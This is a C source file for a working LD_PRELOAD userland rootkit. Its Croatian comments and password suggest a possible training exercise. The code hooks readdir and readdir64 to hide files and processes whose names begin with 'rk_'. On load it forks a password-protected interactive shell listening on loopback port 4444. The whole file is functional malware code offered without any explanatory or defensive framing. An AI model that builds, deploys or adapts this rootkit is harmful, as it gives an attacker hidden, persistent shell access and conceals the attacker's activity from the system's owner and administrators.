#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>
#include <dirent.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/wait.h>

#define MAGIC "rk_"
#define SHELL_PORT 4444
#define SHELL_PASS "vjezba123"

typedef struct dirent64 *(*readdir64_t)(DIR *);
typedef struct dirent   *(*readdir_t)(DIR *);

static int hidden_name(const char *n) {
    return n && strncmp(n, MAGIC, strlen(MAGIC)) == 0;
}

static int hidden_pid(const char *d_name) {
    char path[64], comm[64];
    FILE *f;
    snprintf(path, sizeof(path), "/proc/%s/comm", d_name);
    f = fopen(path, "r");
    if (!f) return 0;
    if (!fgets(comm, sizeof(comm), f)) comm[0] = '\0';
    fclose(f);
    return hidden_name(comm);
}

static int dir_is_proc(DIR *dirp) {
    char path[64], target[256];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", dirfd(dirp));
    ssize_t n = readlink(path, target, sizeof(target) - 1);
    if (n <= 0) return 0;
    target[n] = '\0';
    return strcmp(target, "/proc") == 0;
}

static int should_hide(DIR *dirp, const char *d_name) {
    if (dir_is_proc(dirp))
        return hidden_pid(d_name);
    return hidden_name(d_name);
}

struct dirent64 *readdir64(DIR *dirp) {
    static readdir64_t orig;
    struct dirent64 *e;
    if (!orig) orig = (readdir64_t)dlsym(RTLD_NEXT, "readdir64");
    while ((e = orig(dirp)) && should_hide(dirp, e->d_name)) { /* preskoči */ }
    return e;
}

struct dirent *readdir(DIR *dirp) {
    static readdir_t orig;
    struct dirent *e;
    if (!orig) orig = (readdir_t)dlsym(RTLD_NEXT, "readdir");
    while ((e = orig(dirp)) && should_hide(dirp, e->d_name)) { /* preskoči */ }
    return e;
}

static void backdoor_loop(void) {
    int srv, cli;
    struct sockaddr_in sa;
    char buf[64];

    if (fork() != 0) return;

    srv = socket(AF_INET, SOCK_STREAM, 0);
    sa.sin_family = AF_INET;
    sa.sin_port = htons(SHELL_PORT);
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    bind(srv, (struct sockaddr *)&sa, sizeof(sa));
    listen(srv, 1);

    for (;;) {
        int ok = 0;
        cli = accept(srv, NULL, NULL);
        if (cli < 0) continue;

        send(cli, "pass: ", 6, 0);
        if (read(cli, buf, sizeof(buf)) > 0 && strncmp(buf, SHELL_PASS, strlen(SHELL_PASS)) == 0) {
            ok = 1;
            dup2(cli, 0); dup2(cli, 1); dup2(cli, 2);
            execl("/bin/sh", "rk_shell", "-i", NULL);
        }
        close(cli);
        if (ok) break;
    }
    _exit(0);
}

__attribute__((constructor))
static void rk_init(void) {
    backdoor_loop();
}